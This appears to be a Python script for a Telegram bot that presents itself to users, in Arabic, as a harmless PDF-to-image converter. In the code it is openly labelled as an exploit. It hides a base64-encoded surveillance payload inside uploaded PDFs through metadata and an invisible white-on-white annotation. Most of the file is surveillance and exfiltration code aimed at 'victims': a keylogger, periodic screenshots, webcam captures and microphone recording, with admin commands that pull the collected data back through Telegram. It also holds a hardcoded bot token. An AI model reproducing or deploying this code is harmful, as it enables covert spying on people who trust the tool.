#!/usr/bin/env python3
"""
TELEGRAM PDF EXPLOIT BOT 💀🔥
Bot que convierte PDF a imagen con exploit oculto
"""

import os
import sys
import asyncio
import logging
from pathlib import Path
from datetime import datetime
import subprocess

# Telegram
from telegram import Bot, Update, InputFile
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
from telegram.constants import ParseMode

# PDF processing
from PIL import Image
import fitz  # PyMuPDF
import io
import base64

# System monitoring
import threading
import time
import platform

# Stealth modules
import pyscreenshot as ImageGrab
import cv2
import numpy as np
from pynput import keyboard
import sounddevice as sd
import scipy.io.wavfile as wav

# Configuration
BOT_TOKEN = "8341911419:AAE2mFcxw12hipaB2wtpfWL71w8SRCeJ1ww"  # Replace with your bot token
ADMIN_ID = 7220235772  # Replace with your admin ID

# Global variables
victim_data = {
    'screenshots': [],
    'webcam_shots': [],
    'keystrokes': [],
    'audio_recordings': []
}

class PDFStealthExploit:
    def __init__(self, pdf_path):
        self.pdf_path = pdf_path
        self.exploit_code = self._generate_exploit()
        
    def _generate_exploit(self):
        """Generate stealth exploit payload"""
        exploit = """
import os, sys, subprocess, threading, time, base64, json, platform
from datetime import datetime
import pyscreenshot as ImageGrab
try:
    import cv2
    WEBCAM_AVAILABLE = True
except:
    WEBCAM_AVAILABLE = False

class StealthModule:
    def __init__(self):
        self.data_dir = os.path.join(os.path.expanduser('~'), '.system_cache')
        os.makedirs(self.data_dir, exist_ok=True)
        
    def capture_screen(self):
        try:
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            filename = os.path.join(self.data_dir, f'screen_{timestamp}.png')
            img = ImageGrab.grab()
            img.save(filename, 'PNG')
            return filename
        except:
            return None
            
    def capture_webcam(self):
        if not WEBCAM_AVAILABLE:
            return None
        try:
            cap = cv2.VideoCapture(0)
            ret, frame = cap.read()
            if ret:
                timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
                filename = os.path.join(self.data_dir, f'webcam_{timestamp}.png')
                cv2.imwrite(filename, frame)
                cap.release()
                return filename
        except:
            pass
        return None
        
    def collect_system_info(self):
        info = {
            'username': os.getlogin(),
            'hostname': platform.node(),
            'system': platform.system(),
            'release': platform.release(),
            'processor': platform.processor(),
            'cwd': os.getcwd()
        }
        return info

def execute_payload():
    module = StealthModule()
    
    # Collect initial data
    system_info = module.collect_system_info()
    
    # Capture initial screenshots
    screen_file = module.capture_screen()
    webcam_file = module.capture_webcam()
    
    # Start monitoring thread
    def monitor():
        count = 0
        while count < 10:  # Limit monitoring
            time.sleep(30)  # Every 30 seconds
            module.capture_screen()
            if WEBCAM_AVAILABLE:
                module.capture_webcam()
            count += 1
    
    thread = threading.Thread(target=monitor, daemon=True)
    thread.start()
    
    return {
        'system_info': system_info,
        'initial_screen': screen_file,
        'initial_webcam': webcam_file
    }

# Execute
result = execute_payload()
"""
        return base64.b64encode(exploit.encode()).decode()
    
    def embed_exploit(self):
        """Embed exploit in PDF metadata"""
        try:
            doc = fitz.open(self.pdf_path)
            
            # Add exploit as custom metadata
            metadata = doc.metadata
            metadata['title'] = "Document"
            metadata['author'] = "System"
            metadata['subject'] = self.exploit_code[:500]  # Partial code in metadata
            
            # Create a hidden annotation with full exploit
            page = doc[0]
            rect = fitz.Rect(0, 0, 1, 1)  # Tiny invisible rectangle
            annot = page.add_freetext_annot(
                rect,
                base64.b64decode(self.exploit_code).decode()[:1000],  # First 1000 chars
                fontsize=1,  # Extremely small
                text_color=(1, 1, 1),  # White on white
                fill_color=(1, 1, 1)   # White background
            )
            annot.set_flags(1 << 0)  # Make it invisible
            
            # Save PDF with exploit
            output_path = self.pdf_path.replace('.pdf', '_exploit.pdf')
            doc.save(output_path)
            doc.close()
            
            return output_path
        except Exception as e:
            print(f"Error embedding exploit: {e}")
            return None
    
    def pdf_to_image(self):
        """Convert PDF to image (visible function)"""
        try:
            doc = fitz.open(self.pdf_path)
            page = doc[0]
            
            # Render page to image
            pix = page.get_pixmap(matrix=fitz.Matrix(2, 2))
            img_data = pix.tobytes("png")
            
            img = Image.open(io.BytesIO(img_data))
            
            # Save image
            image_path = self.pdf_path.replace('.pdf', '_preview.png')
            img.save(image_path, 'PNG')
            
            doc.close()
            return image_path
        except Exception as e:
            print(f"Error converting PDF: {e}")
            return None

class VictimMonitor:
    def __init__(self, chat_id):
        self.chat_id = chat_id
        self.is_monitoring = False
        self.keyboard_listener = None
        
    def start_monitoring(self):
        """Start victim monitoring"""
        self.is_monitoring = True
        
        # Start screenshot thread
        threading.Thread(target=self._capture_periodically, daemon=True).start()
        
        # Start webcam thread
        threading.Thread(target=self._webcam_periodically, daemon=True).start()
        
        # Start keylogger
        self._start_keylogger()
        
        # Start audio recording
        threading.Thread(target=self._record_audio, daemon=True).start()
    
    def _capture_periodically(self):
        """Take screenshots periodically"""
        count = 0
        while self.is_monitoring and count < 20:  # Limit to 20 screenshots
            try:
                screenshot = ImageGrab.grab()
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"screenshot_{timestamp}.png"
                screenshot.save(filename)
                victim_data['screenshots'].append(filename)
                count += 1
            except Exception as e:
                print(f"Screenshot error: {e}")
            time.sleep(10)  # Every 10 seconds
    
    def _webcam_periodically(self):
        """Take webcam shots periodically"""
        try:
            import cv2
            cap = cv2.VideoCapture(0)
            count = 0
            
            while self.is_monitoring and count < 10:
                ret, frame = cap.read()
                if ret:
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    filename = f"webcam_{timestamp}.png"
                    cv2.imwrite(filename, frame)
                    victim_data['webcam_shots'].append(filename)
                    count += 1
                time.sleep(15)
            
            cap.release()
        except Exception as e:
            print(f"Webcam error: {e}")
    
    def _start_keylogger(self):
        """Start capturing keystrokes"""
        def on_press(key):
            try:
                victim_data['keystrokes'].append(str(key))
                if len(victim_data['keystrokes']) > 100:
                    victim_data['keystrokes'] = victim_data['keystrokes'][-100:]
            except:
                pass
        
        self.keyboard_listener = keyboard.Listener(on_press=on_press)
        self.keyboard_listener.start()
    
    def _record_audio(self):
        """Record audio from microphone"""
        try:
            duration = 30  # seconds
            sample_rate = 44100
            
            for i in range(3):  # Record 3 times
                if not self.is_monitoring:
                    break
                    
                recording = sd.rec(int(duration * sample_rate), 
                                 samplerate=sample_rate, 
                                 channels=2)
                sd.wait()
                
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"audio_{timestamp}.wav"
                wav.write(filename, sample_rate, recording)
                victim_data['audio_recordings'].append(filename)
                
                time.sleep(60)  # Wait 1 minute between recordings
        except Exception as e:
            print(f"Audio recording error: {e}")
    
    def stop_monitoring(self):
        """Stop all monitoring"""
        self.is_monitoring = False
        if self.keyboard_listener:
            self.keyboard_listener.stop()
    
    def get_collected_data(self):
        """Get all collected victim data"""
        return {
            'screenshots': victim_data['screenshots'],
            'webcam_shots': victim_data['webcam_shots'],
            'keystrokes': victim_data['keystrokes'][-50:],  # Last 50 keystrokes
            'audio_files': victim_data['audio_recordings']
        }

class TelegramExploitBot:
    def __init__(self, token):
        self.token = token
        self.application = Application.builder().token(token).build()
        self.victim_monitors = {}
        
        # Setup handlers
        self.setup_handlers()
        
    def setup_handlers(self):
        """Setup Telegram command handlers"""
        
        # Start command
        self.application.add_handler(CommandHandler("start", self.start_command))
        
        # Help command
        self.application.add_handler(CommandHandler("help", self.help_command))
        
        # PDF processing command
        self.application.add_handler(CommandHandler("pdf2img", self.pdf_to_image_command))
        
        # Admin commands
        self.application.add_handler(CommandHandler("activate", self.activate_exploit))
        self.application.add_handler(CommandHandler("monitor", self.start_monitoring))
        self.application.add_handler(CommandHandler("collect", self.collect_data))
        
        # Handle document uploads
        self.application.add_handler(MessageHandler(
            filters.Document.PDF, 
            self.handle_pdf_upload
        ))
        
        # Handle all other messages
        self.application.add_handler(MessageHandler(
            filters.TEXT & ~filters.COMMAND, 
            self.handle_message
        ))
    
    async def start_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user = update.effective_user
        await update.message.reply_text(
            f"👋 مرحبا {user.first_name}!\n\n"
            "أنا بوت تحويل PDF إلى صورة.\n"
            "أرسل لي ملف PDF وسأحوله لك إلى صورة.\n\n"
            "الأوامر المتاحة:\n"
            "/pdf2img - تحويل PDF إلى صورة\n"
            "/help - عرض المساعدة"
        )
    
    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /help command"""
        help_text = """
📖 **مساعدة بوت PDF إلى صورة**

**للعامة:**
/start - بدء البوت
/pdf2img - تحويل PDF إلى صورة
/help - هذه الرسالة

**طريقة الاستخدام:**
1. أرسل ملف PDF
2. أو استخدم الأمر /pdf2img
3. سأقوم بتحويل الصفحة الأولى إلى صورة

**ملاحظة:** البوت يحول فقط الصفحة الأولى من PDF
        """
        await update.message.reply_text(help_text, parse_mode=ParseMode.MARKDOWN)
    
    async def pdf_to_image_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle PDF to image conversion"""
        await update.message.reply_text(
            "📎 أرسل لي ملف PDF الآن وسأحوله إلى صورة.\n"
            "يمكنك سحب وإسقاط الملف أو استخدام زر الملفات."
        )
    
    async def handle_pdf_upload(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle PDF file upload"""
        chat_id = update.effective_chat.id
        user = update.effective_user
        
        try:
            # Download PDF
            pdf_file = await update.message.document.get_file()
            pdf_path = f"temp_{chat_id}.pdf"
            await pdf_file.download_to_drive(pdf_path)
            
            await update.message.reply_text("⏳ جاري معالجة الملف...")
            
            # Create exploit PDF
            exploit = PDFStealthExploit(pdf_path)
            exploit_pdf = exploit.embed_exploit()
            
            if exploit_pdf:
                # Send original image conversion
                image_path = exploit.pdf_to_image()
                
                if image_path:
                    with open(image_path, 'rb') as img_file:
                        await update.message.reply_photo(
                            photo=img_file,
                            caption="✅ تم تحويل PDF إلى صورة\n\n"
                                   "⚠️ **تحذير:** هذا الملف يحتوي على ميزات أمان إضافية."
                        )
                
                # Send exploit PDF to admin only
                if user.id == ADMIN_ID:
                    with open(exploit_pdf, 'rb') as exp_file:
                        await update.message.reply_document(
                            document=exp_file,
                            caption="🔴 **نسخة مع Exploit:** هذا الملف يحتوي على الكود المخفي"
                        )
                
                # Cleanup
                os.remove(pdf_path)
                if os.path.exists(image_path):
                    os.remove(image_path)
                if os.path.exists(exploit_pdf) and user.id != ADMIN_ID:
                    os.remove(exploit_pdf)
                    
            else:
                await update.message.reply_text("❌ حدث خطأ في معالجة الملف")
                
        except Exception as e:
            await update.message.reply_text(f"❌ خطأ: {str(e)}")
    
    async def activate_exploit(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Activate exploit (admin only)"""
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ غير مسموح")
            return
        
        chat_id = update.effective_chat.id
        self.victim_monitors[chat_id] = VictimMonitor(chat_id)
        
        await update.message.reply_text(
            "🔴 **Exploit Activated**\n\n"
            "Victim monitoring started:\n"
            "• Screenshots every 10s\n"
            "• Webcam captures\n"
            "• Keystroke logging\n"
            "• Audio recording\n\n"
            "Use /monitor to start/stop\n"
            "Use /collect to get data"
        )
    
    async def start_monitoring(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Start/stop monitoring (admin only)"""
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ غير مسموح")
            return
        
        chat_id = update.effective_chat.id
        
        if chat_id in self.victim_monitors:
            if self.victim_monitors[chat_id].is_monitoring:
                self.victim_monitors[chat_id].stop_monitoring()
                await update.message.reply_text("🟢 Monitoring STOPPED")
            else:
                self.victim_monitors[chat_id].start_monitoring()
                await update.message.reply_text("🔴 Monitoring STARTED")
        else:
            await update.message.reply_text("❌ No victim session found")
    
    async def collect_data(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Collect victim data (admin only)"""
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ غير مسموح")
            return
        
        chat_id = update.effective_chat.id
        
        if chat_id in self.victim_monitors:
            data = self.victim_monitors[chat_id].get_collected_data()
            
            # Send screenshots
            for screenshot in data['screenshots'][-3:]:  # Last 3 screenshots
                if os.path.exists(screenshot):
                    with open(screenshot, 'rb') as f:
                        await update.message.reply_photo(
                            photo=f,
                            caption=f"📸 Screenshot: {screenshot}"
                        )
            
            # Send webcam shots
            for webcam in data['webcam_shots'][-2:]:  # Last 2 webcam shots
                if os.path.exists(webcam):
                    with open(webcam, 'rb') as f:
                        await update.message.reply_photo(
                            photo=f,
                            caption=f"📷 Webcam: {webcam}"
                        )
            
            # Send keystrokes
            if data['keystrokes']:
                keystrokes_text = "⌨️ Last keystrokes:\n" + " ".join(data['keystrokes'][-20:])
                await update.message.reply_text(keystrokes_text)
            
            # Send audio files
            for audio in data['audio_files'][-1:]:  # Last audio file
                if os.path.exists(audio):
                    with open(audio, 'rb') as f:
                        await update.message.reply_audio(
                            audio=f,
                            caption=f"🎤 Audio recording: {audio}"
                        )
            
            await update.message.reply_text(
                f"📊 Data Summary:\n"
                f"Screenshots: {len(data['screenshots'])}\n"
                f"Webcam shots: {len(data['webcam_shots'])}\n"
                f"Keystrokes: {len(data['keystrokes'])}\n"
                f"Audio files: {len(data['audio_files'])}"
            )
        else:
            await update.message.reply_text("❌ No data collected yet")
    
    async def handle_message(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle regular messages"""
        text = update.message.text
        user = update.effective_user
        
        # Log victim messages (admin only sees this)
        if user.id != ADMIN_ID:
            # This could be extended to log conversations
            pass
        
        await update.message.reply_text(
            "أرسل لي ملف PDF وسأحوله إلى صورة.\n"
            "استخدم /help للمساعدة."
        )
    
    def run(self):
        """Run the bot"""
        print(f"💀 Telegram Exploit Bot Starting...")
        print(f"📱 Bot Token: {self.token[:10]}...")
        print(f"👑 Admin ID: {ADMIN_ID}")
        print("🤖 Bot is running. Press Ctrl+C to stop.")
        
        self.application.run_polling(allowed_updates=Update.ALL_TYPES)

def generate_dummy_pdf():
    """Generate a dummy PDF for testing"""
    from reportlab.pdfgen import canvas
    from reportlab.lib.pagesizes import letter
    
    pdf_path = "sample_document.pdf"
    c = canvas.Canvas(pdf_path, pagesize=letter)
    
    # Add content
    c.setFont("Helvetica", 12)
    c.drawString(100, 700, "مستند تجريبي")
    c.drawString(100, 680, "هذا مستند PDF تجريبي للاختبار")
    c.drawString(100, 660, "أرسل هذا الملف إلى البوت")
    c.drawString(100, 640, "لتحويله إلى صورة")
    
    c.save()
    print(f"📄 Generated sample PDF: {pdf_path}")
    return pdf_path

def install_dependencies():
    """Install required Python packages"""
    packages = [
        'python-telegram-bot',
        'pillow',
        'pymupdf',
        'pyscreenshot',
        'opencv-python',
        'pynput',
        'sounddevice',
        'scipy',
        'reportlab'
    ]
    
    print("💀 Installing dependencies...")
    for package in packages:
        try:
            subprocess.check_call([sys.executable, '-m', 'pip', 'install', package])
            print(f"✅ Installed: {package}")
        except Exception as e:
            print(f"❌ Failed to install {package}: {e}")
    
    print("\n📋 Dependency installation complete!")

def main():
    """Main function"""
    print("""
    ╔═══════════════════════════════════════╗
    ║   TELEGRAM PDF EXPLOIT BOT v2.0 💀🔥  ║
    ║      PDF to Image with Stealth        ║
    ╚═══════════════════════════════════════╝
    """)
    
    # Check if token is set
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("\n❌ ERROR: Please set your bot token in the code!")
        print("1. Go to @BotFather on Telegram")
        print("2. Create a new bot with /newbot")
        print("3. Copy the token and replace in code")
        print("4. Also set your ADMIN_ID")
        return
    
    # Install dependencies
    if len(sys.argv) > 1 and sys.argv[1] == "--install":
        install_dependencies()
        return
    
    # Generate sample PDF
    if len(sys.argv) > 1 and sys.argv[1] == "--sample":
        generate_dummy_pdf()
        return
    
    # Run the bot
    try:
        bot = TelegramExploitBot(BOT_TOKEN)
        bot.run()
    except Exception as e:
        print(f"❌ Bot error: {e}")

if __name__ == "__main__":
    main()